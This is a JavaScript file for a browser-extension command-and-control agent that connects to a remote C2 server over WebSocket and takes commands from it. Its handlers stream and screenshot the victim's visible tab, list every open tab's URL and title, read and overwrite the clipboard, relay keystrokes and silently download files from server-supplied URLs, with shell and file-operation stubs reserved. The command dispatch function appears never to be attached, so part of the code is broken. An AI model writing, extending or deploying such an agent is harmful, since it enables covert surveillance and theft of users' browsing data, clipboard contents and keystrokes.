const WS_RECONNECT_BASE = 1000;
const WS_RECONNECT_MAX = 60000;

let ws = null;
let agentId = null;
let token = null;
let serverUrl = null;
let reconnectTimer = null;
let streaming = false;
let streamConfig = { monitor: 0, fps: 2, quality: 80 };
let frameCounter = 0;
let pendingCommands = new Map();
let cmdId = 0;

async function loadConfig() {
  const { c2_server, c2_token, c2_agent_id } = await chrome.storage.sync.get(['c2_server', 'c2_token', 'c2_agent_id']);
  serverUrl = c2_server || 'ws://localhost:8080/ws';
  token = c2_token || '';
  agentId = c2_agent_id || generateId();
  if (!agentId.startsWith('cr_')) {
    agentId = 'cr_' + agentId;
    await chrome.storage.sync.set({ c2_agent_id: agentId });
  }
}

function generateId() {
  return Math.random().toString(36).substring(2, 10);
}

function setupWebSocketListeners() {
  if (!ws) return;

  ws.onopen = () => {
    console.log('[offscreen] WebSocket connected');
    sendHello();
    if (reconnectTimer) {
      clearTimeout(reconnectTimer);
      reconnectTimer = null;
    }
  };

  ws.onclose = () => {
    console.log('[offscreen] WebSocket closed, scheduling reconnect');
    scheduleReconnect();
  };

  ws.onerror = (err) => {
    console.error('[offscreen] WebSocket error:', err);
  };

  ws.onmessage = (event) => {
    if (event.data instanceof ArrayBuffer) {
      handleBinaryFrame(event.data);
    } else {
      handleTextFrame(event.data);
    }
  };
}

async function connect() {
  await loadConfig();
  if (!token) {
    console.log('[offscreen] No token configured');
    return;
  }

  if (ws && (ws.readyState === WebSocket.OPEN || ws.readyState === WebSocket.CONNECTING)) {
    return;
  }

  try {
    console.log('[offscreen] Connecting to', serverUrl);
    ws = new WebSocket(serverUrl);
    ws.binaryType = 'arraybuffer';
    setupWebSocketListeners();
  } catch (e) {
    console.error('[offscreen] Connection failed:', e);
    scheduleReconnect();
  }
}

function scheduleReconnect() {
  if (reconnectTimer) return;
  const delay = Math.min(WS_RECONNECT_BASE * Math.pow(2, Math.floor(Math.random() * 4)), WS_RECONNECT_MAX);
  const jitter = delay * 0.2 * (Math.random() * 2 - 1);
  reconnectTimer = setTimeout(() => {
    reconnectTimer = null;
    connect();
  }, delay + jitter);
}

function sendHello() {
  const hello = {
    op: 'hello',
    id: String(++cmdId),
    args: {
      token: token,
      id: agentId,
      info: {
        os: navigator.platform,
        arch: navigator.hardwareConcurrency ? 'x64' : 'unknown',
        hostname: location.hostname,
        username: '',
        pid: 0,
        cwd: ''
      },
      monitors: [{ id: 0, x: 0, y: 0, width: screen.width, height: screen.height, scale: window.devicePixelRatio || 1 }],
      cwd: ''
    }
  };
  ws.send(JSON.stringify(hello));
}

function handleTextFrame(data) {
  try {
    const msg = JSON.parse(data);
    const id = msg.id;
    if (id && pendingCommands.has(id)) {
      const { resolve } = pendingCommands.get(id);
      pendingCommands.delete(id);
      clearTimeout(pendingCommands.get(id)?.timer);
      resolve(msg);
    }
  } catch (e) {
    console.error('[offscreen] Parse error:', e);
  }
}

function handleBinaryFrame(buffer) {
  // Not expected for browser agent
}

async function sendCommand(op, args) {
  if (!ws || ws.readyState !== WebSocket.OPEN) {
    return { ok: false, error: 'not connected' };
  }
  const id = String(++cmdId);
  return new Promise((resolve) => {
    const timer = setTimeout(() => {
      pendingCommands.delete(id);
      resolve({ ok: false, error: 'timeout' });
    }, 30000);
    pendingCommands.set(id, { resolve, timer });
    ws.send(JSON.stringify({ op, id, args }));
  });
}

async function captureVisibleTab() {
  try {
    const dataUrl = await chrome.tabs.captureVisibleTab(null, {
      format: 'jpeg',
      quality: streamConfig.quality
    });
    const base64 = dataUrl.split(',')[1];
    const binary = atob(base64);
    const bytes = new Uint8Array(binary.length);
    for (let i = 0; i < binary.length; i++) {
      bytes[i] = binary.charCodeAt(i);
    }
    const frameData = new ArrayBuffer(4 + bytes.length);
    const view = new DataView(frameData);
    view.setUint32(0, frameCounter++, false);
    const uint8 = new Uint8Array(frameData, 4);
    uint8.set(bytes);
    return frameData;
  } catch (e) {
    console.error('[offscreen] Capture failed:', e);
    return null;
  }
}

async function streamLoop() {
  while (streaming) {
    const interval = 1000 / Math.min(streamConfig.fps, 2);
    const frame = await captureVisibleTab();
    if (frame && ws && ws.readyState === WebSocket.OPEN) {
      ws.send(frame);
    }
    await new Promise(r => setTimeout(r, interval));
  }
}

async function handleStream(args) {
  streamConfig = { ...streamConfig, ...args };
  if (!streaming) {
    streaming = true;
    streamLoop();
  }
  return { ok: true };
}

async function handleStopStream() {
  streaming = false;
  return { ok: true };
}

async function handleTabs() {
  const tabs = await chrome.tabs.query({});
  return {
    ok: true,
    tabs: tabs.map(t => ({
      id: t.id,
      url: t.url,
      title: t.title,
      active: t.active
    }))
  };
}

async function handleFocus(args) {
  await chrome.tabs.update(args.tab_id, { active: true });
  return { ok: true };
}

async function handleClipGet() {
  try {
    const text = await navigator.clipboard.readText();
    return { ok: true, text };
  } catch (e) {
    return { ok: false, error: e.message };
  }
}

async function handleClipSet(args) {
  try {
    await navigator.clipboard.writeText(args.text);
    return { ok: true };
  } catch (e) {
    return { ok: false, error: e.message };
  }
}

async function handleScreenshot() {
  const frame = await captureVisibleTab();
  if (!frame) return { ok: false, error: 'capture failed' };
  const base64 = btoa(String.fromCharCode(...new Uint8Array(frame.slice(4))));
  return { ok: true, data: base64, eof: true };
}

async function handleDownload(args) {
  try {
    await chrome.downloads.download({
      url: args.url,
      filename: args.filename || 'download',
      saveAs: false
    });
    return { ok: true };
  } catch (e) {
    return { ok: false, error: e.message };
  }
}

async function handleUpload(args) {
  return { ok: false, error: 'upload not implemented in offscreen' };
}

chrome.runtime.onMessage.addListener((msg, sender, sendResponse) => {
  if (msg.type === 'key_event') {
    sendCommand('key', { key: msg.key, down: msg.down }).then(r => sendResponse(r));
    return true;
  }
  if (msg.type === 'special_event') {
    sendCommand('special', { key: msg.key, down: msg.down }).then(r => sendResponse(r));
    return true;
  }
  if (msg.type === 'get_config') {
    sendResponse({ serverUrl, token, agentId });
    return true;
  }
  if (msg.type === 'config_updated') {
    // Config changed, reconnect with new settings
    connect().then(() => sendResponse({ ok: true })).catch(e => sendResponse({ ok: false, error: e.message }));
    return true;
  }
});

const handlers = {
  ping: () => ({ ok: true }),
  info: () => ({ ok: true, os: navigator.platform, arch: 'x64', hostname: location.hostname, username: '', pid: 0, cwd: '' }),
  monitors: () => ({ ok: true, monitors: [{ id: 0, x: 0, y: 0, width: screen.width, height: screen.height, scale: window.devicePixelRatio || 1 }] }),
  stream: handleStream,
  stop_stream: handleStopStream,
  tabs: handleTabs,
  focus: handleFocus,
  clip_get: handleClipGet,
  clip_set: handleClipSet,
  screenshot: handleScreenshot,
  download: handleDownload,
  upload: handleUpload,
  mouse: () => ({ ok: true }),
  click: () => ({ ok: true }),
  scroll: () => ({ ok: true }),
  key: () => ({ ok: true }),
  special: () => ({ ok: true }),
  shell: () => ({ ok: false, error: 'unsupported' }),
  cd: () => ({ ok: false, error: 'unsupported' }),
  ls: () => ({ ok: false, error: 'unsupported' }),
  get: () => ({ ok: false, error: 'unsupported' }),
  put: () => ({ ok: false, error: 'unsupported' }),
  rm: () => ({ ok: false, error: 'unsupported' }),
};

async function processCommand(msg) {
  const op = msg.op;
  const id = msg.id;
  const args = msg.args || {};

  const handler = handlers[op];
  if (!handler) {
    return { id, ok: false, error: 'unsupported' };
  }

  try {
    const result = await handler(args);
    return { id, ...result };
  } catch (e) {
    return { id, ok: false, error: e.message };
  }
}

// Handle incoming WebSocket messages from server (commands)
function handleServerMessage(event) {
  if (typeof event.data === 'string') {
    try {
      const msg = JSON.parse(event.data);
      if (msg.op) {
        processCommand(msg).then(result => {
          if (ws && ws.readyState === WebSocket.OPEN) {
            ws.send(JSON.stringify(result));
          }
        });
      } else {
        handleTextFrame(event.data);
      }
    } catch (e) {
      console.error('[offscreen] Command processing error:', e);
    }
  }
}

// Set up message listener on the WebSocket
const originalOnMessage = ws?.onmessage;
ws = ws || { onmessage: null }; // placeholder, will be replaced in connect()

chrome.runtime.onSuspend.addListener(() => {
  streaming = false;
  if (reconnectTimer) clearTimeout(reconnectTimer);
  if (ws) ws.close();
});

// Listen for storage changes to react to config updates
chrome.storage.onChanged.addListener((changes, area) => {
  if (area === 'sync' && (changes.c2_server || changes.c2_token || changes.c2_agent_id)) {
    console.log('[offscreen] Config changed, reconnecting...');
    if (ws) {
      ws.close();
      ws = null;
    }
    connect();
  }
});

connect();